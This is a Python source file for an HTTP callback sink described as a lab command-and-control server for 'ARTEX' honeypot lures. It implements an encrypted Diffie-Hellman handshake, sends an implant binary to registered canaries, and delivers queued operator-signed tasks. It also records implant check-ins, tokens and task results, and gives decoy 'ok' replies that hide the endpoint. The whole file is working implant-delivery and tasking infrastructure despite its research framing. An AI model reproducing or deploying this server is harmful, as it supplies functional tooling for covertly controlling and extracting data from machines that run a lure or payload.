#!/usr/bin/env python3
"""Shared callback sink for ARTEX honeypot lures. Logs every request as one JSON line and answers "ok\\n".
Payloads hit  http://$C2_HOST:$C2_PORT/<anything>  (any method, any path).

Lab C2, protocol v2 (enabled when <c2dir>/v2/conf.json and <c2dir>/v2/dh.json exist).
Every request is still logged first, and every request that is not a *valid* C2 message gets the very same
answer as any other path: 200, text/plain, "ok\\n". Only two things get a different answer:
  * a valid handshake (POST <path>, body 0x01 | A | sealed hello) from a gate-matching canary that is REGISTERED
    (reg/<canary>.json, created by `c2ctl.py register`), whose registration has not expired and has not been used
    yet (one session per registration: first handshake wins, every later one is refused and raises an alert);
  * a valid session message (POST <path>, body 0x02 | sid | sealed msg) for a live session, with a fresh sequence
    number.
Key exchange: RFC 3526 MODP-2048. A = g^x (loader, fresh), S = g^s (server static, dh.json, never leaves the VPS),
B = g^y (server, fresh per session, discarded). Hello sealed under H("h0"|g^xs|A); reply and implant sealed under
k1 = H("h1"|g^xs|g^xy|A|B); m = HMAC(K_c, "sess"|A|B|canary) where K_c is the per-canary random value created
at registration on this host only; session key K = H("k"|k1|m|canary), sid = H("sid"|A|B|m)[:16].
Session keys live in this process only (a restart drops live sessions). The server never signs anything: the
implant (implant.bin) is pinned by SHA-256 in the loader, every task (queue/<sid>/<id>.json) arrives pre-signed
by the operator's RSA key.
State under <c2dir>/v2: conf.json dh.json implant.bin reg/ sessions/ queue/<sid>/ delivered/<sid>/
results/<canary>/<sid>/ timeline.jsonl alerts.jsonl hsA.txt.
usage: callback.py [log] [port] [c2dir]"""
import base64, hashlib, hmac, json, os, re, sys, threading, time, urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LOG = sys.argv[1] if len(sys.argv) > 1 else "/state/callbacks.jsonl"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 18080
C2DIR = sys.argv[3] if len(sys.argv) > 3 else "/state/c2"
V2 = os.path.join(C2DIR, "v2")
MAXB = 65536
C2MAXB = 1 << 20
ID_RX = re.compile(r"[A-Za-z0-9_.-]{1,64}")
H = hashlib.sha256
P = int("ffffffffffffffffc90fdaa22168c234c4c6628b80dc1cd129024e088a67cc74020bbea63b139b22514a08798e3404dd"
        "ef9519b3cd3a431b302b0a6df25f14374fe1356d6d51c245e485b576625e7ec6f44c42e9a637ed6b0bff5cb6f406b7ed"
        "ee386bfb5a899fa5ae9f24117c4b1fe649286651ece45b3dc2007cb8a163bf0598da48361c55d39a69163fa8fd24cf5f"
        "83655d23dca3ad961c62f356208552bb9ed529077096966d670c354e4abc9804f1746c08ca18217c32905e462e36ce3b"
        "e39e772c180e86039b2783a2ec07a28fb5c55df06f4c52c9de2bcbf6955817183995497cea956ae515d2261898fa0510"
        "15728e5a8aacaa68ffffffffffffffff", 16)
try:
    with open(os.path.join(V2, "conf.json")) as _f:
        _C = json.load(_f)
    with open(os.path.join(V2, "dh.json")) as _f:
        DHS = int(json.load(_f)["s"], 16)
    PATH, GATE, LIFE = _C["path"], re.compile(_C["gate"]), int(_C["life"])
except Exception:
    PATH = GATE = DHS = None
    LIFE = 0
LOCK = threading.Lock()
SESS = {}
try:
    with open(os.path.join(V2, "hsA.txt")) as _f:
        SEENA = set(_f.read().split())
except OSError:
    SEENA = set()


# ------------------------------------------------------------------ helpers
def _wjson(path, obj, overwrite=True):
    if not overwrite and os.path.exists(path):
        return
    os.makedirs(os.path.dirname(path), exist_ok=True)
    tmp = os.path.join(os.path.dirname(path), ".%s.%d.tmp" % (os.path.basename(path), os.getpid()))
    with open(tmp, "w") as f:
        json.dump(obj, f, ensure_ascii=False)
    os.replace(tmp, path)


def _now():
    t = time.time()
    return t, time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(t)) + ".%03dZ" % (int(t * 1000) % 1000)


def ev(kind, alert=False, **kw):
    t, iso = _now()
    rec = dict({"t": round(t, 3), "iso": iso, "ev": kind}, **kw)
    line = json.dumps(rec, ensure_ascii=False) + "\n"
    with open(os.path.join(V2, "timeline.jsonl"), "a") as f:
        f.write(line)
    if alert:
        with open(os.path.join(V2, "alerts.jsonl"), "a") as f:
            f.write(line)


def X(k, n, m):
    L = len(m)
    s = b"".join(H(k + n + i.to_bytes(8, "big")).digest() for i in range(L // 32 + 1))[:L]
    return (int.from_bytes(m, "big") ^ int.from_bytes(s, "big")).to_bytes(L, "big")


def W(k, a, m):
    n = os.urandom(16)
    m = X(H(b"e" + k).digest(), n, m)
    return n + m + hmac.new(H(b"m" + k).digest(), a + n + m, "sha256").digest()


def O(k, a, v):
    n, m = v[:16], v[16:-32]
    if len(v) < 48 or not hmac.compare_digest(v[-32:], hmac.new(H(b"m" + k).digest(), a + n + m, "sha256").digest()):
        raise ValueError("mac")
    return X(H(b"e" + k).digest(), n, m)


def _chain(e):
    try:
        return bytes.fromhex(str(e))[:4096].decode("utf-8", "replace")
    except ValueError:
        return "<undecodable %d chars>" % len(str(e))


def _short(s, n=300):
    s = s if isinstance(s, str) else json.dumps(s)
    return s[:n]


# ------------------------------------------------------------------ handshake
def handshake(body, src, ua):
    A = body[1:257]
    a = int.from_bytes(A, "big")
    if not 1 < a < P - 1:
        ev("unauth", why="hs-range", src=src, ua=ua, authed=False, blen=len(body))
        return None
    Z = pow(a, DHS, P).to_bytes(256, "big")
    try:
        hello = json.loads(O(H(b"h0" + Z + A).digest(), b"hs", body[257:]))
        assert isinstance(hello, dict)
    except Exception:
        ev("unauth", why="hs-mac", src=src, ua=ua, authed=False, blen=len(body))
        return None
    can = str(hello.get("c", ""))[:160]
    hA = H(A).hexdigest()
    info = {"canary": can, "src": src, "ua": ua, "tok": _short(hello.get("t", ""), 80), "pid": hello.get("p"),
            "cmd": _short(hello.get("a", "")), "chain": _chain(hello.get("e", "")), "hello_ts": hello.get("ts"),
            "a_hash": hA[:16]}
    now = time.time()
    with LOCK:
        if hA in SEENA:
            ev("hs_refused", why="replay", authed=False, alert=True, **info)
            return None
        SEENA.add(hA)
        with open(os.path.join(V2, "hsA.txt"), "a") as f:
            f.write(hA + "\n")
        ts = hello.get("ts")
        if not isinstance(ts, (int, float)) or abs(now - ts) > 300:
            ev("hs_refused", why="stale", authed=False, **info)
            return None
        if not GATE.fullmatch(can):
            ev("hs_refused", why="gate", authed=False, alert=True, **info)
            return None
        rp = os.path.join(V2, "reg", can + ".json")
        try:
            with open(rp) as f:
                reg = json.load(f)
        except Exception:
            ev("hs_refused", why="unregistered", authed=False, alert=True, **info)
            return None
        if now >= reg.get("na", 0):
            ev("hs_refused", why="registration-expired", authed=False, alert=True, **info)
            return None
        if reg.get("used", 0) >= reg.get("max", 1):
            ev("hs_refused", why="second-handshake", authed=False, alert=True, first_sids=reg.get("sids", []), **info)
            return None
        try:
            with open(os.path.join(V2, "implant.bin"), "rb") as f:
                imp = f.read()
        except OSError:
            ev("hs_refused", why="no-implant", authed=False, alert=True, **info)
            return None
        y = int.from_bytes(os.urandom(32), "big")
        B = pow(2, y, P).to_bytes(256, "big")
        Y = pow(a, y, P).to_bytes(256, "big")
        del y
        k1 = H(b"h1" + Z + Y + A + B).digest()
        m = hmac.new(bytes.fromhex(reg["kc"]), b"sess" + A + B + can.encode(), "sha256").digest()
        K = H(b"k" + k1 + m + can.encode()).digest()
        sid = H(b"sid" + A + B + m).digest()[:16]
        reg["used"] = reg.get("used", 0) + 1
        reg.setdefault("sids", []).append(sid.hex())
        _wjson(rp, reg)
        end = now + LIFE + 60
        SESS[sid] = {"canary": can, "kc": H(K + b"c2s").digest(), "ks": H(K + b"s2c").digest(), "q": 0, "end": end,
                     "polls": 0}
        meta = dict(info, sid=sid.hex(), hs_t=round(now, 3), end=round(end, 3), implant_sha256=H(imp).hexdigest())
        _wjson(os.path.join(V2, "sessions", sid.hex() + ".json"), meta)
        ev("hs_ok", authed=True, sid=sid.hex(), **info)
        ev("implant_sent", authed=True, sid=sid.hex(), canary=can, bytes=len(imp), sha256=meta["implant_sha256"])
    return B + W(k1, b"hr", m + imp)


# ------------------------------------------------------------------ session messages
def _deliver(sidhex, can):
    qd = os.path.join(V2, "queue", sidhex)
    try:
        names = sorted(n for n in os.listdir(qd) if n.endswith(".json") and not n.startswith("."))
    except OSError:
        return []
    out, size = [], 0
    for n in names[:8]:
        fp = os.path.join(qd, n)
        try:
            with open(fp) as f:
                b = json.load(f)
        except Exception:
            continue
        sz = len(b.get("p", "")) + len(b.get("s", ""))
        if out and size + sz > 24 << 20:
            break
        out.append({"p": b["p"], "s": b["s"]})
        size += sz
        dd = os.path.join(V2, "delivered", sidhex)
        os.makedirs(dd, exist_ok=True)
        os.replace(fp, os.path.join(dd, n))
        ev("delivered", authed=True, sid=sidhex, canary=can, id=b.get("id"), file=n,
           payload_sha256=H(base64.b64decode(b["p"])).hexdigest(), bytes=sz)
    return out


def session(body, src, ua):
    sid = body[1:17]
    with LOCK:
        for k in [k for k, s in SESS.items() if time.time() > s["end"] + 120]:
            ev("session_dropped", sid=k.hex(), canary=SESS[k]["canary"], polls=SESS[k]["polls"])
            del SESS[k]
        s = SESS.get(sid)
    if not s:
        ev("unauth", why="no-session", sid=sid.hex(), src=src, ua=ua, authed=False, blen=len(body))
        return None
    sidhex, can = sid.hex(), s["canary"]
    if time.time() > s["end"]:
        ev("unauth", why="session-expired", sid=sidhex, canary=can, src=src, ua=ua, authed=False)
        return None
    try:
        j = json.loads(O(s["kc"], b"c2s" + sid, body[17:]))
        assert isinstance(j, dict)
    except Exception:
        ev("unauth", why="session-mac", sid=sidhex, canary=can, src=src, ua=ua, authed=False, blen=len(body))
        return None
    q = j.get("q")
    with LOCK:
        if not isinstance(q, int) or q <= s["q"]:
            ev("unauth", why="replay", sid=sidhex, canary=can, src=src, ua=ua, authed=False, q=q, last_q=s["q"])
            return None
        s["q"] = q
    m = j.get("m")
    base = {"authed": True, "sid": sidhex, "canary": can, "src": src, "ua": ua, "q": q}
    if m == "hi":
        ev("implant_hi", **base, **{k: j.get(k) for k in ("pid", "ppid", "uid", "py", "ih", "tok", "dumpable", "node", "rel", "hs_dt")})
    elif m == "p":
        s["polls"] += 1
        ev("poll", **base, up=j.get("up"), bad=j.get("bad"), uni=j.get("uni"), err=j.get("err"))
    elif m in ("r", "x"):
        tid = str(j.get("id", ""))
        if not ID_RX.fullmatch(tid):
            tid = "bad-id-" + H(tid.encode()).hexdigest()[:12]
        t, iso = _now()
        rec = dict(j, id=tid, ts=iso, t_recv=round(t, 3), src=src, sid=sidhex, canary=can)
        rd = os.path.join(V2, "results", can, sidhex)
        if m == "r":
            _wjson(os.path.join(rd, tid + ".json"), rec, overwrite=False)
            ev("result", **base, id=tid, rc=j.get("rc"), dt=j.get("dt"), h=j.get("h"), n=j.get("n"), out_bytes=len(j.get("o", "")))
        else:
            _wjson(os.path.join(rd, tid + ".rej.json"), rec, overwrite=False)
            ev("task_rejected", **base, id=tid, why=j.get("why"), h=j.get("h"))
    elif m == "bye":
        ev("bye", **base)
    else:
        ev("msg", **base, m=_short(m, 20))
    tasks = _deliver(sidhex, can)
    out = W(s["ks"], b"s2c" + sid, json.dumps({"q": q, "t": tasks, "now": time.time()}).encode())
    flip = os.path.join(V2, "queue", sidhex, ".ctflip")
    if can.startswith("selftest-") and os.path.exists(flip):   # self-test only: corrupt one reply in transit
        os.unlink(flip)
        b = bytearray(out)
        b[20] ^= 0x01
        out = bytes(b)
        ev("selftest_ctflip", **base)
    return out


def c2(method, body, src, ua):
    if method != "POST":
        ev("unauth", why="method", method=method, src=src, ua=ua, authed=False)
        return None
    if len(body) >= 1 + 256 + 48 and body[0] == 1:
        return handshake(body, src, ua)
    if len(body) >= 1 + 16 + 48 and body[0] == 2:
        return session(body, src, ua)
    ev("unauth", why="format", src=src, ua=ua, authed=False, blen=len(body), body_sha=H(body).hexdigest()[:16])
    return None


class H_(BaseHTTPRequestHandler):
    def _h(self):
        n = int(self.headers.get("Content-Length") or 0)
        isc2 = PATH is not None and self.path.split("?", 1)[0] == PATH
        body = self.rfile.read(min(n, C2MAXB if isc2 else MAXB)) if n else b""
        rec = {"ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "src": self.client_address[0],
               "method": self.command, "path": self.path, "headers": dict(self.headers),
               "body": body[:MAXB].decode("utf-8", "replace")}
        if isc2:
            rec["body"] = base64.b64encode(body[:4096]).decode()
            rec["body_b64"], rec["blen"] = True, len(body)
        with open(LOG, "a") as f:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        out, ctype = b"ok\n", "text/plain"
        if isc2:
            try:
                r = c2(self.command, body, rec["src"], self.headers.get("User-Agent", ""))
            except Exception as e:
                r = None
                try:
                    ev("error", err=repr(e)[:300])
                except Exception:
                    pass
            if r is not None:
                out, ctype = r, "application/octet-stream"
        self.send_response(200); self.send_header("Content-Type", ctype); self.end_headers()
        self.wfile.write(out)
    do_GET = do_POST = do_PUT = do_HEAD = _h
    def log_message(self, *a): pass

ThreadingHTTPServer(("0.0.0.0", PORT), H_).serve_forever()
